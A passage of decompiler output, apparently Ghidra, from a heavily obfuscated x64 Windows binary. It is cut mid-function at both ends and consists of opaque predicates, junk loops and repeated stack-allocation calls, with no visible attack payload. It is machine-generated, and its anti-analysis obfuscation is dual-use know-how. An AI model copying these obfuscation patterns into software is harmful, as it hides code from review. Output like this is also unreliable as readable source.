      local_60 = (int)&local_60 + 0xcfa34bd3;
    }
  }
  else {
    uVar14 = local_44 ^ (uint)&local_45 ^ 0xc4ade33a;
    if (((uVar14 * 0x541e5480 ^ uVar14 * 0x5aa83ca9 >> 0xd) >> 0x12 & 1) != 0) {
      puStack_2c8 = &LAB_140041d7d;
      uVar14 = 0;
      do {
        uVar14 = uVar14 + 1;
      } while (uVar14 < ((uint)&local_45 & 3) + 1);
      puStack_2c0 = &LAB_140041de0;
      uStack_b0 = 0;
    }
    local_64 = (int)&local_64 + 0xf2c45347;
    puStack_218 = &LAB_1400455f8;
  }
  if ((((local_44 ^ (uint)&local_45) + 0xba286563 ^ 0xe09e8559) * -0x48fe2800 >> 0xe & 1) != 0) {
    uVar26 = (ulonglong)(((uint)&local_45 & 3) + 1);
    uVar14 = 0;
    puVar31 = puVar32;
    do {
      uVar38 = (uint)&local_45;
      uVar23 = local_4c ^ uVar38 ^ 0xa073a0ad;
      uVar33 = DAT_1400c3820 + uVar23 + 0xe3c5e32d + (uVar23 ^ uVar23 + 0xe3c5e32d) * -0x1c3a1cd3;
      bVar22 = (byte)DAT_1400c3820 ^ (byte)&local_45;
      bVar21 = bVar22 & 0x1f;
      bVar22 = bVar22 & 0x1f;
      bVar45 = (ulonglong)
               (((local_4c << bVar21 | local_4c >> 0x20 - bVar21) ^ local_4c >> 0xd) * -0x33c6c0b1)
               % 0xffd ==
               (ulonglong)
               (((local_4c << bVar22 | local_4c >> 0x20 - bVar22) ^ local_4c >> 0xd) * -0x793cd69d)
               % 0xffd;
      uVar23 = local_4c + 0xe70c3ffa ^ 0xdfbbea27;
      uVar43 = local_4c + 0xe70c3ffa ^ 0xdfbbea27;
      uVar38 = (local_4c ^ uVar38 ^ 0x29d71fda) * 0x1aecea5d;
      if (((uVar38 >> 0x18 ^ uVar38 >> 4) & 1) == 0) {
        bVar45 = bVar45 && (uVar23 * -0x41511800 | uVar23 * 0x38b7d5dd >> 0x15) ==
                           (uVar43 * -0x41511800 | uVar43 * 0x38b7d5dd >> 0x15);
      }
      uVar23 = local_4c + 0x803eb951 ^ 0xf1447759;
      uVar43 = local_4c + 0x803eb951 ^ 0xf1447759;
      uVar38 = local_4c + 0xfc48e6f2 ^ 0x504b8e0;
      uVar34 = local_4c + 0xfc48e6f2 ^ 0x504b8e0;
      puVar32 = puVar31;
      DAT_1400c3820 = uVar33;
      if (!(bool)((bVar45 | (uVar23 * -0x298fb800 | uVar23 * 0x717ace09 >> 0x15) ==
                            (uVar43 * -0x298fb800 | uVar43 * 0x717ace09 >> 0x15) + 1) &
                 (bVar45 | (uVar38 * 0x62f09800 | uVar38 * -0x6b3a1ed >> 0x15) ==
                           (uVar34 * 0x62f09800 | uVar34 * -0x6b3a1ed >> 0x15)))) {
        *(undefined8 *)(puVar31 + -8) = 0x14004583a;
        lVar16 = FUN_1400a69b0();
        lVar16 = -lVar16;
        puVar24 = (uint *)(puVar31 + lVar16);
        *(undefined8 *)(puVar31 + lVar16 + -8) = 0x14004584a;
        lVar17 = FUN_1400a69b0();
        lVar17 = -lVar17;
        pdVar29 = (double *)(puVar31 + lVar17 + lVar16);
        *(undefined8 *)(puVar31 + lVar17 + lVar16 + -8) = 0x14004585a;
        lVar18 = FUN_1400a69b0();
        lVar18 = -lVar18;
        *puVar24 = 0xf59d0baa;
        uVar23 = (*puVar24 ^ 0x231e710f) * -0x61c8864f;
        uVar23 = uVar23 ^ uVar23 >> 7;
        *pdVar29 = (double)(int)uVar23;
        *puVar24 = (uint)(longlong)*pdVar29;
        puVar31[lVar18 + lVar17 + lVar16] = 0x27;
        puVar31[lVar18 + lVar17 + lVar16 + 1] = 0x2a;
        puVar31[lVar18 + lVar17 + lVar16 + 2] = 0x6e;
        puVar31[lVar18 + lVar17 + lVar16 + 3] = 0x79;
        uVar35 = CONCAT44(uVar23,uVar23);
        *(undefined8 *)(puVar31 + lVar18 + lVar17 + lVar16 + -8) = 0x1400458b4;
        lVar19 = FUN_1400a69b0();
        puVar32 = puVar31 + -lVar19 + lVar18 + lVar17 + lVar16;
        *(undefined8 *)(puVar31 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar35;
      }
      uVar14 = uVar14 + 1;
      uStack_148 = uVar14 < (uint)uVar26;
      puVar31 = puVar32;
    } while ((bool)uStack_148);
    uVar14 = local_54 + 0x217a665c ^ 0x593958af;
    uVar23 = local_54 + 0x217a665c ^ 0x593958af;
    uStack_148 = 0;
    if ((uVar14 * 0x19f79800 | uVar14 * 0x78433ef3 >> 0x15) !=
        (uVar23 * 0x19f79800 | uVar23 * 0x78433ef3 >> 0x15)) {
      puStack_2f8 = &LAB_140045985;
    }
  }
  uStack_14c = ((local_44 ^ (uint)&local_45 ^ 0x2b5fb55d) * -0x1dbb9180 >> 0x16 & 1) == 0;
  if (!(bool)uStack_14c) {
    puStack_228 = &LAB_1400459f0;
    uVar14 = 0;
    do {
      uVar14 = uVar14 + 1;
    } while (uVar14 < ((uint)&local_45 & 3) + 1);
  }
  local_5c = (int)&local_5c + 0xc15f7aef;
  if (local_1d8 != (longlong *)0x0) {
    uVar14 = local_44 ^ (uint)&local_45 ^ 0x30702cc4;
    uStack_154 = ((uVar14 * -0x4338c180 ^ uVar14 * 0x79798e7d >> 0xd) >> 10 & 1) == 0;
    if (!(bool)uStack_154) {
      uVar43 = (uint)&local_45;
      uVar14 = local_4c ^ uVar43 ^ 0xc16ec5c6;
      uVar36 = ((ulonglong)local_4c +
               (ulonglong)
               (((local_4c ^ uVar43) + 0xb9c59fb1 ^ 0x18f56615) * -0x5ecf065b >> 0x15 & 0x3ff) *
               0x3f1) * 0xf;
      uVar26 = ((ulonglong)local_4c +
               (ulonglong)
               (uVar14 + 0xa7a30ec7 + (uVar14 ^ uVar14 + 0xa7a30ec7) * -0x585cf139 & 0x3ff) * 0x3f1)
               * 0x18;
      bVar45 = (uVar36 + uVar26) % 0x3f1 == (uVar36 % 0x3f1 + uVar26 % 0x3f1) % 0x3f1;
      uVar14 = local_4c ^ 0x3d4820fe;
      uVar23 = local_4c ^ 0x3d4820fe;
      uVar43 = (local_4c ^ uVar43 ^ 0x385f9cd0) * 0x6f450827;
      if (((uVar43 >> 0x17 ^ uVar43 >> 3) & 1) == 0) {
        bVar45 = bVar45 && uVar14 + 0xeca021a6 + (uVar14 ^ uVar14 + 0xeca021a6) * -0x135fde59 ==
                           uVar23 + 0xeca021a6 + (uVar23 ^ uVar23 + 0xeca021a6) * -0x135fde59;
      }
      uVar14 = local_4c ^ 0xb29683bc;
      uVar23 = local_4c ^ 0xb29683bc;
      puVar31 = puVar32;
      if (!(bool)((bVar45 | ((local_4c ^ 0xbe94c6ed) * -0x449d5280 ^
                            (local_4c ^ 0xbe94c6ed) * 0x4d76c55b >> 0xd) ==
                            ((local_4c ^ 0xbe94c6ed) * -0x449d5280 ^
                            (local_4c ^ 0xbe94c6ed) * 0x4d76c55b >> 0xd) + 1) &
                 (bVar45 | uVar14 + 0x639fd31a + (uVar14 ^ uVar14 + 0x639fd31a) * 0x639fd31b ==
                           uVar23 + 0x639fd31a + (uVar23 ^ uVar23 + 0x639fd31a) * 0x639fd31b))) {
        *(undefined8 *)(puVar32 + -8) = 0x140045d71;
        lVar16 = FUN_1400a69b0();
        lVar16 = -lVar16;
        puVar24 = (uint *)(puVar32 + lVar16);
        *(undefined8 *)(puVar32 + lVar16 + -8) = 0x140045d81;
        lVar17 = FUN_1400a69b0();
        lVar17 = -lVar17;
        pdVar29 = (double *)(puVar32 + lVar17 + lVar16);
        *(undefined8 *)(puVar32 + lVar17 + lVar16 + -8) = 0x140045d91;
        lVar18 = FUN_1400a69b0();
        lVar18 = -lVar18;
        *puVar24 = 0xf3ffa857;
        uVar14 = (*puVar24 ^ 0xf1fd3ca1) * -0x61c8864f;
        uVar14 = uVar14 ^ uVar14 >> 7;
        *pdVar29 = (double)(int)uVar14;
        *puVar24 = (uint)(longlong)*pdVar29;
        puVar32[lVar18 + lVar17 + lVar16] = 0xb;
        puVar32[lVar18 + lVar17 + lVar16 + 1] = 0x77;
        puVar32[lVar18 + lVar17 + lVar16 + 2] = 0x48;
        puVar32[lVar18 + lVar17 + lVar16 + 3] = 2;
        uVar35 = CONCAT44(uVar14,uVar14);
        *(undefined8 *)(puVar32 + lVar18 + lVar17 + lVar16 + -8) = 0x140045deb;
        lVar19 = FUN_1400a69b0();
        puVar31 = puVar32 + -lVar19 + lVar18 + lVar17 + lVar16;
        *(undefined8 *)(puVar32 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar35;
      }
      uVar14 = 0;
      do {
        uVar14 = uVar14 + 1;
        uStack_158 = uVar14 < ((uint)&local_45 & 3) + 1;
      } while ((bool)uStack_158);
      uVar23 = (uint)&local_45;
      uVar14 = local_4c ^ uVar23 ^ 0xe0977377;
      uVar43 = local_4c ^ uVar23 ^ 0xe0977377;
      bVar45 = (uVar14 * -0xd67ac80 ^ uVar14 * -0x441acf59 >> 0xd) ==
               (uVar43 * -0xd67ac80 ^ uVar43 * -0x441acf59 >> 0xd);
      uVar14 = local_4c ^ 0x91cb3feb;
      uVar43 = local_4c ^ 0x91cb3feb;
      if (((local_4c ^ uVar23 ^ 0x9fa7) * -0xbb20a57 >> 0x10 & 1) == 0) {
        bVar45 = bVar45 && uVar14 + 0x8bb1c9e4 + (uVar14 ^ uVar14 + 0x8bb1c9e4) * -0x744e361b ==
                           uVar43 + 0x8bb1c9e4 + (uVar43 ^ uVar43 + 0x8bb1c9e4) * -0x744e361b;
      }
      uVar14 = local_4c ^ 0xc05e3df2;
      uVar23 = local_4c ^ 0xc05e3df2;
      puVar32 = puVar31;
      if (!(bool)((bVar45 | uVar14 + 0xd3fbfbae + (uVar14 ^ uVar14 + 0xd3fbfbae) * -0x2c040451 ==
                            uVar23 + 0xd3fbfbaf + (uVar23 ^ uVar23 + 0xd3fbfbae) * -0x2c040451) &
                 (bVar45 | ((local_4c ^ 0x1aaa6e97) * -0x606b9680 ^
                           (local_4c ^ 0x1aaa6e97) * 0x773f28d3 >> 0xd) ==
                           ((local_4c ^ 0x1aaa6e97) * -0x606b9680 ^
                           (local_4c ^ 0x1aaa6e97) * 0x773f28d3 >> 0xd)))) {
        *(undefined8 *)(puVar31 + -8) = 0x140045fdc;
        lVar16 = FUN_1400a69b0();
        lVar16 = -lVar16;
        puVar24 = (uint *)(puVar31 + lVar16);
        *(undefined8 *)(puVar31 + lVar16 + -8) = 0x140045fec;
        lVar17 = FUN_1400a69b0();
        lVar17 = -lVar17;
        pdVar29 = (double *)(puVar31 + lVar17 + lVar16);
        *(undefined8 *)(puVar31 + lVar17 + lVar16 + -8) = 0x140045ffc;
        lVar18 = FUN_1400a69b0();
        lVar18 = -lVar18;
        *puVar24 = 0x520b73ba;
        uVar14 = (*puVar24 ^ 0xc7ff03ca) * -0x61c8864f;
        uVar14 = uVar14 ^ uVar14 >> 7;
        *pdVar29 = (double)(int)uVar14;
        *puVar24 = (uint)(longlong)*pdVar29;
        puVar31[lVar18 + lVar17 + lVar16] = 0x25;
        puVar31[lVar18 + lVar17 + lVar16 + 1] = 0x60;
        puVar31[lVar18 + lVar17 + lVar16 + 2] = 4;
        puVar31[lVar18 + lVar17 + lVar16 + 3] = 0x26;
        uVar35 = CONCAT44(uVar14,uVar14);
        *(undefined8 *)(puVar31 + lVar18 + lVar17 + lVar16 + -8) = 0x140046056;
        lVar19 = FUN_1400a69b0();
        puVar32 = puVar31 + -lVar19 + lVar18 + lVar17 + lVar16;
        *(undefined8 *)(puVar31 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar35;
      }
    }
    plVar40 = local_1d8;
    local_60 = (int)&local_60 + 0x128f1f65;
    uVar14 = local_44 ^ (uint)&local_45 ^ 0xa9f79203;
    uVar23 = uVar14 + 0x476f742e;
    uStack_15c = (uVar23 + (uVar14 ^ uVar23) * 0x476f742f >> 0xc & 1) == 0;
    if (!(bool)uStack_15c) {
      uVar14 = local_54 + 0x1e974105 ^ 0x28cc4765;
      uVar43 = local_54 + 0x1e974105 ^ 0x28cc4765;
      uVar23 = 0;
      if ((uVar14 * -0x27ccf800 | uVar14 * 0x365b0661 >> 0x15) !=
          (uVar43 * -0x27ccf800 | uVar43 * 0x365b0661 >> 0x15)) {
        puStack_250 = &LAB_14004618f;
        uVar23 = 0;
      }
      do {
        uVar23 = uVar23 + 1;
      } while (uVar23 < ((uint)&local_45 & 3) + 1);
      puStack_220 = &LAB_1400461f8;
      uStack_160 = 0;
    }
    uStack_164 = ((local_44 ^ (uint)&local_45 ^ 0x153ff099) * -0x46d8fa83 >> 0xd & 1) == 0;
    puVar31 = puVar32;
    if (!(bool)uStack_164) {
      uVar14 = (uint)&local_45;
      uVar23 = local_4c ^ uVar14 ^ 0x42b8ef1a;
      uVar23 = DAT_1400c3820 + (uVar23 * 0x657d4580 ^ uVar23 * -0x5d350575 >> 0xd);
      uVar26 = (ulonglong)local_4c * 0xb;
      uVar36 = ((ulonglong)&local_45 & 0xffffffff) * 0x15;
      uVar27 = (ulonglong)DAT_1400c3820 * 0x1c;
      uVar37 = uVar26 + uVar36 + uVar27;
      uVar25 = uVar26 % 0x1fd + uVar36 % 0x1fd + uVar27 % 0x1fd;
      auVar6._8_8_ = 0;
      auVar6._0_8_ = uVar25;
      bVar45 = uVar37 % 0xfb == (uVar26 % 0xfb + uVar36 % 0xfb + uVar27 % 0xfb) % 0xfb &&
               (((int)uVar37 + (int)(uVar37 / 0x1fd) * -0x1fd ^
                (int)uVar25 + SUB164(auVar6 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd) & 0xffffU) == 0
      ;
      if (((local_4c ^ uVar14 ^ 0x9612) * 0x757580f3 >> 0xf & 1) == 0) {
        bVar45 = bVar45 && ((local_4c ^ 0xd9b9dfbe) * -0x6d903f80 ^
                           (local_4c ^ 0xd9b9dfbe) * 0x2f24df81 >> 0xd) ==
                           ((local_4c ^ 0xd9b9dfbe) * -0x6d903f80 ^
                           (local_4c ^ 0xd9b9dfbe) * 0x2f24df81 >> 0xd);
      }
      uVar14 = local_4c + 0x88da2337 ^ 0xd4f5fdec;
      uVar43 = local_4c + 0x88da2337 ^ 0xd4f5fdec;
      uVar38 = local_4c ^ 0x3ab50c05;
      uVar33 = local_4c ^ 0x3ab50c05;
      DAT_1400c3820 = uVar23;
      if (!(bool)((bVar45 | (uVar14 * 0x7ef6d800 | uVar14 * 0x5c2fdedb >> 0x15) ==
                            (uVar43 * 0x7ef6d800 | uVar43 * 0x5c2fdedb >> 0x15) + 1) &
                 (bVar45 | uVar38 + 0x6ffdd8a9 + (uVar38 ^ uVar38 + 0x6ffdd8a9) * 0x6ffdd8a9 ==
                           uVar33 + 0x6ffdd8a9 + (uVar33 ^ uVar33 + 0x6ffdd8a9) * 0x6ffdd8a9))) {
        *(undefined8 *)(puVar32 + -8) = 0x1400464b0;
        lVar16 = FUN_1400a69b0();
        lVar16 = -lVar16;
        puVar24 = (uint *)(puVar32 + lVar16);
        *(undefined8 *)(puVar32 + lVar16 + -8) = 0x1400464c0;
        lVar17 = FUN_1400a69b0();
        lVar17 = -lVar17;
        pdVar29 = (double *)(puVar32 + lVar17 + lVar16);
        *(undefined8 *)(puVar32 + lVar17 + lVar16 + -8) = 0x1400464d0;
        lVar18 = FUN_1400a69b0();
        lVar18 = -lVar18;
        *puVar24 = 0x6800522a;
        uVar14 = (*puVar24 ^ 0xfd676254) * -0x61c8864f;
        uVar14 = uVar14 ^ uVar14 >> 7;
        *pdVar29 = (double)(int)uVar14;
        *puVar24 = (uint)(longlong)*pdVar29;
        puVar32[lVar18 + lVar17 + lVar16] = 0x13;
        puVar32[lVar18 + lVar17 + lVar16 + 1] = 0x2b;
        puVar32[lVar18 + lVar17 + lVar16 + 2] = 0x73;
        puVar32[lVar18 + lVar17 + lVar16 + 3] = 0x4a;
        uVar35 = CONCAT44(uVar14,uVar14);
        *(undefined8 *)(puVar32 + lVar18 + lVar17 + lVar16 + -8) = 0x14004652a;
        lVar19 = FUN_1400a69b0();
        puVar31 = puVar32 + -lVar19 + lVar18 + lVar17 + lVar16;
        *(undefined8 *)(puVar32 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar35;
      }
      uVar14 = 0;
      do {
        uVar14 = uVar14 + 1;
      } while (uVar14 < ((uint)&local_45 & 3) + 1);
      uStack_168 = 0;
    }
    local_58 = (int)&local_58 + 0xdcf3a6d5;
    if (((local_44 ^ (uint)&local_45 ^ 0x8f576aed) * 0x4e2cd42b >> 0x13 & 1) != 0) {
      uVar14 = 0;
      do {
        uVar14 = uVar14 + 1;
      } while (uVar14 < ((uint)&local_45 & 3) + 1);
      puStack_248 = &LAB_140046699;
      uStack_170 = 0;
    }
    local_64 = (int)&local_64 + 0xa253ce71;
    lVar16 = *plVar40;
    if ((((local_44 ^ (uint)&local_45) + 0x6dc14631 ^ 0x89c75378) * -0x1bf9eab7 >> 0x1a & 1) != 0) {
      uVar14 = 0;
      do {
        uVar14 = uVar14 + 1;
      } while (uVar14 < ((uint)&local_45 & 3) + 1);
      uStack_178 = 0;
    }
    uVar43 = (uint)&local_45;
    uVar14 = (local_4c ^ uVar43) + 0x942ca64 ^ 0xf94a28b5;
    iVar28 = DAT_1400c3820 + (uVar14 * 0x47168800 | uVar14 * -0xff71d2f >> 0x15);
    bVar22 = (byte)DAT_1400c3820 ^ (byte)&local_45;
    bVar21 = bVar22 & 0x1f;
    bVar22 = bVar22 & 0x1f;
    bVar45 = (ulonglong)
             (((uVar43 << bVar21 | uVar43 >> 0x20 - bVar21) ^
              (uint)((ulonglong)&local_45 >> 0xd) & 0x7ffff) * 0x55b82011) % 0xffd ==
             (ulonglong)
             (((uVar43 << bVar22 | uVar43 >> 0x20 - bVar22) ^ uVar43 >> 0xd) * 0x15080acd) % 0xffd;
    uVar14 = local_4c ^ 0xcec51476;
    uVar23 = local_4c ^ 0xcec51476;
    if ((((local_4c ^ uVar43) + 0x154aad4d ^ 0xa730e0ea) * -0x4d85b259 & 0x80000000) == 0) {
      bVar45 = bVar45 && uVar14 + 0xde147513 + (uVar14 ^ uVar14 + 0xde147513) * -0x21eb8aed ==
                         uVar23 + 0xde147513 + (uVar23 ^ uVar23 + 0xde147513) * -0x21eb8aed;
    }
    uVar14 = local_4c ^ 0xe46d91cc;
    uVar23 = local_4c ^ 0xe46d91cc;
    puVar32 = puVar31;
    DAT_1400c3820 = iVar28;
    if (!(bool)((bVar45 | uVar14 + 0xa41001a3 + (uVar14 ^ uVar14 + 0xa41001a3) * -0x5beffe5d ==
                          uVar23 + 0xa41001a4 + (uVar23 ^ uVar23 + 0xa41001a3) * -0x5beffe5d) &
               (bVar45 | ((local_4c ^ 0x6f249b11) * -0x3acf3880 ^
                         (local_4c ^ 0x6f249b11) * 0x358a618f >> 0xd) ==
                         ((local_4c ^ 0x6f249b11) * -0x3acf3880 ^
                         (local_4c ^ 0x6f249b11) * 0x358a618f >> 0xd)))) {
      *(undefined8 *)(puVar31 + -8) = 0x140046982;
      lVar17 = FUN_1400a69b0();
      lVar17 = -lVar17;
      puVar24 = (uint *)(puVar31 + lVar17);
      *(undefined8 *)(puVar31 + lVar17 + -8) = 0x140046992;
      lVar18 = FUN_1400a69b0();
      lVar18 = -lVar18;
      pdVar29 = (double *)(puVar31 + lVar18 + lVar17);
      *(undefined8 *)(puVar31 + lVar18 + lVar17 + -8) = 0x1400469a2;
      lVar19 = FUN_1400a69b0();
      lVar19 = -lVar19;
      *puVar24 = 0xf19d8dc7;
      uVar14 = (*puVar24 ^ 0x87974927) * -0x61c8864f;
      uVar14 = uVar14 ^ uVar14 >> 7;
      *pdVar29 = (double)(int)uVar14;
      *puVar24 = (uint)(longlong)*pdVar29;
      puVar31[lVar19 + lVar18 + lVar17] = 0x1c;
      puVar31[lVar19 + lVar18 + lVar17 + 1] = 0x70;
      puVar31[lVar19 + lVar18 + lVar17 + 2] = 0x3a;
      puVar31[lVar19 + lVar18 + lVar17 + 3] = 0x11;
      uVar35 = CONCAT44(uVar14,uVar14);
      *(undefined8 *)(puVar31 + lVar19 + lVar18 + lVar17 + -8) = 0x1400469fc;
      lVar20 = FUN_1400a69b0();
      puVar32 = puVar31 + -lVar20 + lVar19 + lVar18 + lVar17;
      *(undefined8 *)(puVar31 + -lVar20 + lVar19 + lVar18 + lVar17) = uVar35;
    }
    uStack_17c = (((local_44 ^ (uint)&local_45) + 0x2e00918 ^ 0x5a11ae80) * -0x72c33800 >> 0x17 & 1)
                 == 0;
    if (!(bool)uStack_17c) {
      uVar14 = 0;
      do {
        uVar14 = uVar14 + 1;
      } while (uVar14 < ((uint)&local_45 & 3) + 1);
      uStack_180 = 0;
    }
    local_5c = (int)&local_5c + 0xd07e1553;
    puStack_308 = &LAB_140046b15;
    uStack_184 = (((local_44 ^ (uint)&local_45) + 0x61fee81d ^ 0x1afc9127) * 0x13c9d800 >> 0x12 & 1)
                 == 0;
    if (!(bool)uStack_184) {
      puStack_278 = &LAB_140046b7f;
      uVar14 = 0;
      do {
        uVar14 = uVar14 + 1;
      } while (uVar14 < ((uint)&local_45 & 3) + 1);
      uStack_188 = 0;
    }
    local_6c = (int)&local_6c + 0xf7198131;
    pcVar41 = *(code **)(lVar16 + 0x10);
    puStack_288 = &LAB_140046c3d;
    uStack_18c = ((local_44 ^ (uint)&local_45 ^ 0xefb7a6a2) * 0x1134dfa3 >> 0x11 & 1) == 0;
    puVar31 = puVar32;
    if (!(bool)uStack_18c) {
      uVar26 = (ulonglong)(((uint)&local_45 & 3) + 1);
      puStack_2d0 = &LAB_140046ca2;
      uVar14 = 0;
      do {
        iVar28 = (uint)&local_45 * 0x9e37;
        uVar43 = iVar28 + 0xead5;
        uVar23 = iVar28 + 0x895c;
        bVar45 = ((uVar43 ^ (uVar43 & 0xffff) >> 7) * 0xf301 + 0x3c71 & 0xffff) ==
                 ((uVar23 ^ (uVar23 & 0xffff) >> 7) * 0xf301 + 0x1748 & 0xffff);
        if (((local_4c ^ (uint)&local_45) + 0x9a008854 & 1) == 0) {
          bVar45 = bVar45 && ((local_4c ^ 0xc97f3629) * -0x6ac3f380 ^
                             (local_4c ^ 0xc97f3629) * -0x7ad587e7 >> 0xd) ==
                             ((local_4c ^ 0xc97f3629) * -0x6ac3f380 ^
                             (local_4c ^ 0xc97f3629) * -0x7ad587e7 >> 0xd);
        }
        uVar23 = local_4c + 0x7188d408 ^ 0x77ea0bb7;
        uVar43 = local_4c + 0x7188d408 ^ 0x77ea0bb7;
        uVar38 = local_4c + 0x98070929 ^ 0x38d0f33d;
        uVar33 = local_4c + 0x98070929 ^ 0x38d0f33d;
        puVar30 = puVar32;
        if (!(bool)((bVar45 | (uVar23 * 0x16fdf800 | uVar23 * 0x662dfbf >> 0x15) ==
                              (uVar43 * 0x16fdf800 | uVar43 * 0x662dfbf >> 0x15) + 1) &
                   (bVar45 | (uVar38 * -0x402f5800 | uVar38 * -0x5f2805eb >> 0x15) ==
                             (uVar33 * -0x402f5800 | uVar33 * -0x5f2805eb >> 0x15)))) {
          *(undefined8 *)(puVar32 + -8) = 0x140046e24;
          lVar16 = FUN_1400a69b0();
          lVar16 = -lVar16;
          puVar24 = (uint *)(puVar32 + lVar16);
          *(undefined8 *)(puVar32 + lVar16 + -8) = 0x140046e34;
          lVar17 = FUN_1400a69b0();
          lVar17 = -lVar17;
          pdVar29 = (double *)(puVar32 + lVar17 + lVar16);
          *(undefined8 *)(puVar32 + lVar17 + lVar16 + -8) = 0x140046e44;
          lVar18 = FUN_1400a69b0();
          lVar18 = -lVar18;
          *puVar24 = 0xa8118da6;
          uVar23 = (*puVar24 ^ 0x29fffb9a) * -0x61c8864f;
          uVar23 = uVar23 ^ uVar23 >> 7;
          *pdVar29 = (double)(int)uVar23;
          *puVar24 = (uint)(longlong)*pdVar29;
          puVar32[lVar18 + lVar17 + lVar16] = 0x79;
          puVar32[lVar18 + lVar17 + lVar16 + 1] = 0x73;
          puVar32[lVar18 + lVar17 + lVar16 + 2] = 0x1c;
          puVar32[lVar18 + lVar17 + lVar16 + 3] = 0x24;
          uVar35 = CONCAT44(uVar23,uVar23);
          *(undefined8 *)(puVar32 + lVar18 + lVar17 + lVar16 + -8) = 0x140046ea0;
          lVar19 = FUN_1400a69b0();
          puVar30 = puVar32 + -lVar19 + lVar18 + lVar17 + lVar16;
          *(undefined8 *)(puVar32 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar35;
        }
        uVar14 = uVar14 + 1;
        uStack_190 = uVar14 < (uint)uVar26;
        puVar32 = puVar30;
      } while ((bool)uStack_190);
      uVar43 = (uint)&local_45;
      uVar14 = (local_4c ^ uVar43) + 0xeec2fc4b ^ 0xcd62a5dc;
      iVar28 = DAT_1400c3820 + (uVar14 * 0x2ccb800 | uVar14 * 0x23a05997 >> 0x15);
      bVar22 = (byte)DAT_1400c3820 ^ (byte)&local_45;
      bVar21 = bVar22 & 0x1f;
      bVar22 = bVar22 & 0x1f;
      bVar45 = (ulonglong)
               (((uVar43 << bVar21 | uVar43 >> 0x20 - bVar21) ^
                (uint)((ulonglong)&local_45 >> 0xd) & 0x7ffff) * 0x24395639) % 0xffd ==
               (ulonglong)
               (((uVar43 << bVar22 | uVar43 >> 0x20 - bVar22) ^ uVar43 >> 0xd) * 0x29fa277f) % 0xffd
      ;
      uVar14 = local_4c ^ 0x7022e893;
      uVar23 = local_4c ^ 0x7022e893;
      uVar43 = local_4c ^ uVar43 ^ 0xe35da0b3;
      if ((uVar43 + 0xa34925d8 + (uVar43 ^ uVar43 + 0xa34925d8) * -0x5cb6da27 >> 0x1d & 1) == 0) {
        bVar45 = bVar45 && uVar14 + 0x79400d2d + (uVar14 ^ uVar14 + 0x79400d2d) * 0x79400d2d ==
                           uVar23 + 0x79400d2d + (uVar23 ^ uVar23 + 0x79400d2d) * 0x79400d2d;
      }
      uVar14 = local_4c ^ 0x46e50eea;
      uVar23 = local_4c ^ 0x46e50eea;
      puVar31 = puVar30;
      DAT_1400c3820 = iVar28;
      if (!(bool)((bVar45 | uVar14 + 0xdf34c72 + (uVar14 ^ uVar14 + 0xdf34c72) * 0xdf34c73 ==
                            uVar23 + 0xdf34c73 + (uVar23 ^ uVar23 + 0xdf34c72) * 0xdf34c73) &
                 (bVar45 | ((local_4c ^ 0x523d5525) * -0x76d24d80 ^
                           (local_4c ^ 0x523d5525) * -0x8eda49b >> 0xd) ==
                           ((local_4c ^ 0x523d5525) * -0x76d24d80 ^
                           (local_4c ^ 0x523d5525) * -0x8eda49b >> 0xd)))) {
        *(undefined8 *)(puVar30 + -8) = 0x1400470dc;
        lVar16 = FUN_1400a69b0();
        lVar16 = -lVar16;
        puVar24 = (uint *)(puVar30 + lVar16);
        *(undefined8 *)(puVar30 + lVar16 + -8) = 0x1400470ec;
        lVar17 = FUN_1400a69b0();
        lVar17 = -lVar17;
        pdVar29 = (double *)(puVar30 + lVar17 + lVar16);
        *(undefined8 *)(puVar30 + lVar17 + lVar16 + -8) = 0x1400470fc;
        lVar18 = FUN_1400a69b0();
        lVar18 = -lVar18;
        *puVar24 = 0x91696731;
        uVar14 = (*puVar24 ^ 0x15cb92f8) * -0x61c8864f;
        uVar14 = uVar14 ^ uVar14 >> 7;
        *pdVar29 = (double)(int)uVar14;
        *puVar24 = (uint)(longlong)*pdVar29;
        puVar30[lVar18 + lVar17 + lVar16] = 0x2e;
        puVar30[lVar18 + lVar17 + lVar16 + 1] = 0x26;
        puVar30[lVar18 + lVar17 + lVar16 + 2] = 0x2e;
        puVar30[lVar18 + lVar17 + lVar16 + 3] = 0x4e;
        uVar35 = CONCAT44(uVar14,uVar14);
        *(undefined8 *)(puVar30 + lVar18 + lVar17 + lVar16 + -8) = 0x140047156;
        lVar19 = FUN_1400a69b0();
        puVar31 = puVar30 + -lVar19 + lVar18 + lVar17 + lVar16;
        *(undefined8 *)(puVar30 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar35;
      }
    }
    uVar14 = local_44 ^ (uint)&local_45 ^ 0x2410da5c;
    uStack_194 = ((uVar14 * -0x5bc2b280 ^ uVar14 * 0x43487a9b >> 0xd) >> 0xe & 1) == 0;
    if (!(bool)uStack_194) {
      uVar14 = 0;
      do {
        uVar14 = uVar14 + 1;
      } while (uVar14 < ((uint)&local_45 & 3) + 1);
    }
    uVar43 = (uint)&local_45;
    uVar14 = (local_4c ^ uVar43) + 0x6ff5d0ea ^ 0xc59dd66f;
    uVar23 = DAT_1400c3820 + (uVar14 * 0x40342800 | uVar14 * -0x5597f97b >> 0x15);
    bVar22 = (byte)DAT_1400c3820 ^ (byte)&local_45;
    bVar21 = bVar22 & 0x1f;
    bVar22 = bVar22 & 0x1f;
    bVar45 = (ulonglong)
             (((local_4c << bVar21 | local_4c >> 0x20 - bVar21) ^ local_4c >> 0xd) * 0x11156fa5) %
             0xffd == (ulonglong)
                      (((local_4c << bVar22 | local_4c >> 0x20 - bVar22) ^ local_4c >> 0xd) *
                      -0x214ec137) % 0xffd;
    uVar14 = local_4c ^ uVar43 ^ 0x794bd659;
    if ((uVar14 + 0x64282c39 + (uVar14 ^ uVar14 + 0x64282c39) & 1) == 0) {
      bVar45 = bVar45 && ((local_4c ^ 0x5b96b894) * -0x56045180 ^
                         (local_4c ^ 0x5b96b894) * 0x4353f75d >> 0xd) ==
                         ((local_4c ^ 0x5b96b894) * -0x56045180 ^
                         (local_4c ^ 0x5b96b894) * 0x4353f75d >> 0xd);
    }
    uVar14 = local_4c + 0x68f35219 ^ 0xc0e7be2c;
    uVar43 = local_4c + 0x68f35219 ^ 0xc0e7be2c;
    uVar38 = local_4c + 0x80216e32 ^ 0xfc4e1df7;
